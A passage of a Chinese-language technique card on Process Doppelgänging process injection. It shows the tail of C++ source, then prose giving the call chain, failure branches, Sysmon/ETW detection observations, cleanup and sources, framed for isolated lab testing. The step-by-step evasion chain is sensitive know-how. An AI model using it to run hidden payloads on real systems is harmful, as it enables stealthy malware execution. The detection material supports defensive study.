        if (GetExitCodeProcess(hProcess, &code) && code == 0) {
            log_line(LogLevel::INFO, "process.exited", 0, "child exited: exit_code=0");
            g_state.close_all(); return 0;
        }
        log_line(LogLevel::ERROR, "process.exited", 2, "child exited with nonzero status",
                 "E_INTERNAL: child exit_code=" + std::to_string(code));
        g_state.close_all(); return 2;
    }
    TerminateProcess(hProcess, 1); WaitForSingleObject(hProcess, 5000);
    log_line(LogLevel::WARN, "terminate.ok", 2, "wait failed or timed out, child terminated",
             w == WAIT_TIMEOUT ? "E_TIMEOUT: wait timed out" : "E_INTERNAL: wait failed");
    g_state.close_all(); return 2;
}
```
条件：仅在已授权隔离靶场或自有测试虚拟机使用；`<PAYLOAD_PE>` 为操作者自备无害 AMD64 PE32+ 且无外部导入/CLR/TLS，临时目录须在本地 NTFS 卷；运行前可用 `--selftest` 做离线校验；禁止对系统进程、PPL/受保护进程、第三方进程或生产主机运行，禁止提交编译产物、样例 PE 与真实恶意载荷。
检测/噪声：事务 API 遥测（`CreateTransaction`、`CreateFileTransactedW`、KTM 事务对象、NTFS minifilter 事务日志）、`NtCreateSection(SEC_IMAGE)`、`NtCreateProcessEx` 带非空 `SectionHandle`、`NtCreateThreadEx`，以及进程映像与磁盘不符（路径指向已回滚、不存在的文件，或 `GetMappedFileNameW` 为空）；详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessDoppelganging.cpp KtmW32.lib Userenv.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `ProcessDoppelganging.exe`，编译产物不提交）。

## 预期行为与失败分支

正常链路：`merge` 四层配置并校验（`config.loaded`）→ 临时卷本地 NTFS 检查（`fs.ntfs`）→ 读取并校验 `<PAYLOAD_PE>` 的 DOS/NT 签名、PE32+/AMD64、节表、入口与无导入约束（`pe.payload`）→ 解析 10 个 ntdll 导出（`api.resolved`）→ 生成唯一临时路径并删除占位文件（`temp.delete`）→ `CreateTransaction`（`tx.create`）→ `CreateFileTransactedW(CREATE_NEW)`（`file.transacted`）→ `NtWriteFile` 写 PE（`file.write`）→ `NtCreateSection(SEC_IMAGE)`（`section.image`）→ 关闭事务文件句柄（`file.close`）→ `NtRollbackTransaction`（`tx.rollback`）→ `NtCreateProcessEx(Section)`（`process.create`）→ 读远程 PEB 计算入口（`peb.read`）→ `RtlCreateProcessParametersEx` 构造归一化参数（`params.build`）→ 同地址写入参数与环境并更新 `PEB.ProcessParameters`（`params.copy`、`peb.update`）→ `NtCreateThreadEx(entryVa)`（`thread.create`）→ `WaitForSingleObject` + `GetExitCodeProcess`（`process.exited`）→ 守卫释放全部资源并退出 0。自备测试载荷正常退出（退出码 0）时进程退出 0；载荷返回非 0 时记 `process.exited` 并退出 2。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 命令行未知参数、缺值、`--wait-ms` 非整数或越界 | 合并阶段拒绝，不创建事务与进程 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 合并阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8、超 1 MiB 或尾随内容 | 读配置阶段拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符（应为字符串却给数字等） | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未显式提供 `<PAYLOAD_PE>`，仅靠编译期占位符默认值 | 校验阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| 路径超 260 字符、非合法 UTF-8、位于系统目录/Program Files 或为当前程序自身 | 护栏拒绝，不读 PE、不创建事务 | 1 | `E_ARG`（`fatal`） |
| 临时目录不在本地 NTFS 卷（ReFS/SMB/可移动盘等） | `fs.ntfs` 拒绝，提示 TxF 不可用 | 3 | `E_VERIFY`（`fs.ntfs`） |
| 载荷文件不存在、不可读或超过 64 MiB | 读文件阶段拒绝 | 1 | `E_NOT_FOUND`（`fatal`） |
| DOS/NT 签名错误、`e_lfanew` 越界、非 PE32+/AMD64、DLL、`SizeOfImage` 不合理、节表或入口越界 | PE 头校验拒绝 | 3 | `E_VERIFY`（`pe.payload`） |
| `<PAYLOAD_PE>` 含导入目录、延迟导入、CLR 头或 TLS 目录 | 拒绝加载并提示需提供最小无导入测试 PE | 3 | `E_VERIFY`（`pe.payload`） |
| ntdll 缺少任一所需导出 | 不创建事务与进程 | 2 | `E_INTERNAL`（`api.resolved`） |
| `GetTempFileNameW` 或删除占位文件失败 | 不创建事务 | 1、4 或 2 | `E_NOT_FOUND`/`E_PERM`/`E_INTERNAL`（`temp.delete`） |
| `CreateTransaction` 返回 `INVALID_HANDLE_VALUE` | 按 Win32 错误码判读，拒绝访问归 4 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`tx.create`） |
| `CreateFileTransactedW` 失败（含 `ERROR_TRANSACTIONS_UNSUPPORTED_REMOTE`） | 守卫回滚/关闭事务并删除临时路径 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`file.transacted`） |
| `NtWriteFile` 失败或短写 | 守卫关闭句柄、回滚事务、清理临时路径 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`file.write`） |
| `NtCreateSection(SEC_IMAGE)` 非成功（较新系统限制或 EDR/策略拦截事务文件映像） | 关闭事务文件句柄、回滚事务、清理临时路径；不回退到 delete-pending 或非事务写盘 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`section.image`） |
| `NtRollbackTransaction` 失败 | 关闭 `hSection`、回滚或关闭事务句柄、删除残留临时文件 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`tx.rollback`） |
| `NtCreateProcessEx` 失败（`STATUS_ACCESS_DENIED`、`STATUS_IMAGE_MACHINE_TYPE_MISMATCH` 等） | 关闭 `hSection` 与临时路径；无进程对象残留 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`process.create`） |
| 读 PEB、构参或同地址远程写入失败 | 守卫 `TerminateProcess` 已创建进程对象并等待回收 | 1、2 或 4 | `E_ARG`/`E_PERM`/`E_INTERNAL`（`peb.read`、`params.copy`、`peb.update`） |
| `NtCreateThreadEx` 失败 | 守卫 `TerminateProcess` 并等待回收，关闭节与临时路径 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`thread.create`） |
| `WaitForSingleObject` 超时或失败 | 记 WARN，`TerminateProcess` 自建测试进程并等待回收 | 2 | `E_TIMEOUT`（超时）/`E_INTERNAL`（`terminate.ok`） |
| 子进程正常退出但退出码非 0 | 记 `process.exited` 及退出码，按失败返回 | 2 | `E_INTERNAL` |
| `--selftest` | 只校验配置、路径、NTFS 卷与 PE 头并输出样例日志行 | 0/1/3 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft Learn、Sysinternals Sysmon 说明与库内检测资料整理；本卡只做静态撰写与核对，未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命名以 `sysmon64 -s` 输出和部署配置为准，命中条件与阈值需在隔离靶场核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md) 第 3.2/3.5 节、[幽灵化与事务空洞逐段拆解](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。

- **事务 API 与 KTM 遥测（本卡最强信号）**：`KtmW32!CreateTransaction` 创建事务对象、`Kernel32!CreateFileTransactedW`（库内 [transacted_file.cpp](../../../内存与执行环境/进程注入家族/上游原文/transacted_hollowing/transacted_file.cpp) `:18`、`:23` 为上游同链路实现）在 NTFS 上创建临时文件、`NtRollbackTransaction` 撤销目录项。可观测来源包括：ETW `Microsoft-Windows-Kernel-Process`/`Microsoft-Windows-Kernel-File`（具体 TxF/KTM 事件字段与是否默认启用**写卡时回填**）、内核 KTM 回调与 NTFS minifilter 的事务日志（`IRP_MJ_CREATE` 带事务上下文、`TxF` miniversion 脏视图写、回滚记录）、以及安全审计 4656/4663（若开启对象访问审计）。普通应用极少使用 TxF，按「同一进程先建 KTM 事务、再事务性创建临时文件、随后回滚且进程映像来自未提交文件」关联可显著降低误报；Sysmon 默认事件集**不直接记录** `CreateTransaction`/`CreateFileTransacted` 参数。
- **Sysmon 事件 ID 1（ProcessCreate）与安全日志 4688 的异常表现**：本卡走 `NtCreateProcessEx` 而非 `CreateProcessW`，`Microsoft-Windows-Sysmon/Operational` 事件 1 与安全日志 4688 可能缺失、或 `Image`/`ParentImage` 与常规进程树不一致（库内 [检测映射.md](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1 节记为「4688 缺失/映像路径为空」）。本程序自身启动会产生 Sysmon 1/4688，`CommandLine` 含 `--payload`、`--config`、`--selftest`，可用 `ParentProcessId`/`ProcessGuid` 与后续子进程关联。具体在 Windows 10/11 各版本上 `NtCreateProcessEx` 是否触发事件 1 及其 `Image` 字段取值：**写卡时回填**（未在本机实测）。
- **Sysmon 事件 ID 11（FileCreate）与临时文件痕迹**：`GetTempFileNameW(L"csk")` 在 `%TEMP%` 创建唯一路径后立刻删除，事务内 `CREATE_NEW` 写入再回滚；文件时间线短且最终磁盘无文件。库内 transacted_hollowing 上游实现使用 `GetTempFileNameW(L"TH")`，故其检测映射记录 `\Windows\Temp\TH*.tmp` 类临时名；本卡前缀为 `cskf`，不可直接套用 `TH*.tmp` 规则。Sysmon 11 记录 `UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`TargetFilename`、`CreationUtcTime`、`Hashes`，可搜临时目录中「创建后迅速消失且无提交哈希」的短命文件；命中率与 minifilter 事务写可见性：**写卡时回填**。
- **进程映像与磁盘不符（核心内存判据）**：进程参数中的 `ImagePathName` 指向已回滚、磁盘上不存在的临时路径；`QueryFullProcessImageNameW`/`GetProcessImageFileNameW` 与该路径对应，但对路径取文件哈希或打开读取失败；主模块由 `SEC_IMAGE` 节映射，内存类型为 `MEM_IMAGE`（非 `MEM_PRIVATE`、无 RWX 节），节权限保持原 PE 的权限，且 `GetMappedFileNameW` 可能为空或指向已消失的临时名；磁盘上找不到与内存中 DOS/NT 头、节内容、入口点一致的可打开文件。`Sysmon` 事件 25（ProcessTampering，`Type` 含 `Image is replaced`/`Image is locked`/`File is locked` 等）针对 hollowing/herpaderping 更为常见，本卡不走 `NtUnmapViewOfSection` 或磁盘覆写，事件 25 是否触发**写卡时回填**；Sysmon 官方事件说明见 [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)。
- **Sysmon 事件 ID 7（ImageLoad）、8（CreateRemoteThread）、10（ProcessAccess）**：本卡以 `NtCreateThreadEx` 在**自建新进程**内创建首线程，正常路径不调用 `CreateRemoteThread`、不对既存进程 `OpenProcess`，故事件 8 与跨进程事件 10 不应出现；若出现，应排查其他注入行为。事件 7 记录 `ImageLoaded`、`Hashes`、`Signed`、`SignatureStatus`，本卡主模块来自事务节，通常无对应磁盘映像加载事件，模块列表与入口代码缺少可核对的已签名文件。
- **ETW-TI 与内核回调**：具备 `Microsoft-Windows-Threat-Intelligence` 专用消费者或内核回调能力的 EDR 可观测 `NtCreateSection`（`AllocationAttributes` 含 `SEC_IMAGE`、文件句柄为事务文件）、`NtCreateProcessEx`（`SectionHandle` 非空）、`NtCreateThreadEx` 与 `NtRollbackTransaction`；普通 Sysmon/ETW 会话收不到 ETW-TI（库内 [检测映射.md](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1、5 节）。ETW-TI 中各事件的字段枚举与 `SEC_IMAGE` 参数可见性：**写卡时回填**。
- **ATT&CK 回填**：`T1055.013`（Process Injection: Process Doppelgänging，父技术 `T1055` Process Injection，战术 Defense Evasion/TA0005 与 Privilege Escalation/TA0004；库内 [T1055.html](../../../../参考资料/引用原文/公开文章与工具选编/MITRE-ATTACK/原始HTML/T1055.html) 的 `T1055` 子技术表与 [官方页](https://attack.mitre.org/techniques/T1055/013/)）。与同族 `T1055.012`（Process Hollowing）、`T1055.015`（Process Ghosting）按「事务写盘 vs 挂起替换 vs delete-pending」区分；库内 [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 收录 `T1055.012` 的 Atomic Red Team 静态对照，不含 `T1055.013` 原子测试。SIGMA/具体检测规则命中阈值、KTM 事务遥测字段与 Sysmon 1/11/25 在本卡调用链上的实际触发条件：**写卡时回填**（未在本机实测）。

## 清理与回滚

- 程序内回滚与清理：任何失败路径都调用 `g_state.close_all()`，按「线程 → 进程 → 节 → 事务文件 → 事务」顺序关闭句柄；若回滚尚未成功，事务最后一个句柄关闭时由 KTM 自动回滚；`params` 调 `RtlDestroyProcessParameters`、环境块调 `DestroyEnvironmentBlock`，并检查 `txPath` 是否残留 0 字节文件，存在则 `DeleteFileW`。在 `NtCreateProcessEx` 成功而 `NtCreateThreadEx` 失败，或等待超时/子进程未正常退出时，调用 `TerminateProcess(hProcess, 1)` + `WaitForSingleObject(hProcess, 5000)` 回收本卡创建的进程对象。编译产生的可执行文件不提交入库。
- 手工复核与结束残留进程：若工具被强行终止，事务由 KTM 在句柄关闭时自动回滚，残留的自建测试子进程按 PID 结束，例如 `taskkill /PID 1234 /F` 或 PowerShell `Stop-Process -Id 1234 -Force`（示例数字换成实际 PID）；不要按映像名批量结束系统进程。检查 `%TEMP%\csk*.tmp` 是否有本卡残留占位文件并逐一确认后删除。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与日志：删除隔离靶场中的自备 `<PAYLOAD_PE>`、编译产物 `ProcessDoppelganging.exe` 与 `.obj`、临时配置 `cskf.json`、重定向的 `stderr` 日志与自检脚本；核对工作目录与仓库中只保留本卡 Markdown，没有二进制、PE 样本、日志与脚本。
- 清理环境变量与配置：PowerShell `Remove-Item Env:CSKF_PAYLOAD_PE, Env:CSKF_LOG_LEVEL, Env:CSKF_CONFIG`（或逐个 `Remove-Item Env:CSKF_*`），Bash `unset CSKF_PAYLOAD_PE CSKF_LOG_LEVEL CSKF_CONFIG`，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集 TxF/KTM 或 Sysmon 事件临时安装 minifilter、启用审计策略或调整 Sysmon 配置，用备份配置或 `auditpol /restore` 恢复，并 `sysmon64 -c` 重新加载测试前配置，删除采集到的 evtx 副本与临时日志，复核配置与测试前一致、无本卡工具与测试子进程残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-22 需求行、调用链与检测观测要求；本次只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-22 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[幽灵化与事务空洞逐段拆解](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)：Doppelgänging 机制、ETW-TI 可见性边界、内存-磁盘一致性验证。
- [transacted_hollowing/README.md](../../../内存与执行环境/进程注入家族/上游原文/transacted_hollowing/README.md)、[transacted_file.cpp](../../../内存与执行环境/进程注入家族/上游原文/transacted_hollowing/transacted_file.cpp)：TxF 事务建立映像节与回滚后节仍有效的上游实现。
- [process_ghosting/main.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/main.cpp)、[herpaderping/README.md](../../../内存与执行环境/进程注入家族/上游原文/herpaderping/README.md)：`NtCreateProcessEx`/参数构造与同族差别对照。
- [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)：4688 与 Sysmon 1/7/10/11/25 分工。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[T1055.html](../../../../参考资料/引用原文/公开文章与工具选编/MITRE-ATTACK/原始HTML/T1055.html)：`T1055` 子技术表与 `T1055.012` 静态对照。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | 标题与发布者 | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- | --- |
| Microsoft Learn | Transactional NTFS (TxF)（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/fileio/transactional-ntfs-portal> | 文档页 2026-12-22 核对 | TxF 自 Windows Vista 起提供、基于 KTM、未来 Windows 版本可能不可用 |
| Microsoft Learn | Alternatives to using Transactional NTFS（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/fileio/deprecation-of-txf> | 文档页 2026-12-22 核对 | Microsoft 建议在将来可能弃用 TxF 的前提下改用替代方案 |
| Microsoft Learn | CreateTransaction function (ktmw32.h)（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/ktmw32/nf-ktmw32-createtransaction> | 文档页 2026-12-22 核对 | `CreateOptions`/`IsolationLevel`/`IsolationFlags` 为 0、失败返回 `INVALID_HANDLE_VALUE`、关闭最后句柄触发回滚 |
| Microsoft Learn | CreateFileTransactedW function (winbase.h)（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createfiletransacteda> | 文档页 2026-12-22 核对 | 仅本地对象、SMB 3.0 与 ReFS/CSVFS 不支持、`hTransaction` 语义、提交/回滚前须关闭句柄 |
| Microsoft Learn | Sysmon events / Sysmon（Microsoft Sysinternals） | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | v15.31（2026-12-15 页面版本） | 事件 1/7/8/10/11/25 语义与 Schema |
| MITRE ATT&CK | Process Injection: Process Doppelgänging, T1055.013（The MITRE Corporation） | <https://attack.mitre.org/techniques/T1055/013/> | 在线条目（2026-12-22 核对） | `T1055.013` 编号、父技术 `T1055` 与战术归属 |
| GitHub（库内上游原文） | transacted_hollowing（hasherezade） | <https://github.com/hasherezade/transacted_hollowing> | 提交 `d180e247c9870787979ea7104beb97cfd568e051`（库内拆解注释记录） | `transacted_file.cpp` 事务建节与回滚链路 |
| GitHub（库内上游原文） | process_ghosting（hasherezade） | <https://github.com/hasherezade/process_ghosting> | 提交 `1b2c607902d0c98380469741f9d34b9001e7bea1`（库内拆解注释记录） | `NtCreateProcessEx` 与参数构造对照 |
| GitHub（库内上游原文） | Process Herpaderping（Johnny Shaw） | <https://github.com/johnnyshaw/ProcessHerpaderping> | 写卡时回填 | `transact -> write -> map -> rollback -> execute` 与 Herpaderping 差别对照 |

未在官方文档中取得稳定结论或未在本机实测的事项：`NtCreateProcessEx` 在 Windows 10/11 各版本上触发 Sysmon 1/4688 与事件 25 的实际条件、TxF/KTM 事务遥测在 ETW `Microsoft-Windows-Kernel-File` 中的事件与字段、minifilter 对事务脏视图写的可见性与临时文件规则命中率、归一化参数同地址写入在不同内存布局下的成功率、无 CRT/SEH 初始化路径对自备测试 PE 的限制、较新系统与 EDR 策略对 `NtCreateSection(SEC_IMAGE)` 事务文件的拦截码分布、事件 10 的实际 `GrantedAccess` 与 `CallTrace`，均留待隔离靶场回填；本卡证据状态为「文档核对」，不写成靶场实测。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、Windows SDK/MSVC 版本号、MITRE ATT&CK 编号、上游仓库与 URL 归各自发布方所有，仅作出处标注与事实核对；第三方文档与源码的完整内容和使用条款以对应许可与 URL 为准。文中不包含真实地址、令牌、凭据、密钥、主机名与真实恶意 PE，示例路径、基址、PID 与日志时间戳均为虚构。

取得日期：2026-12-22。
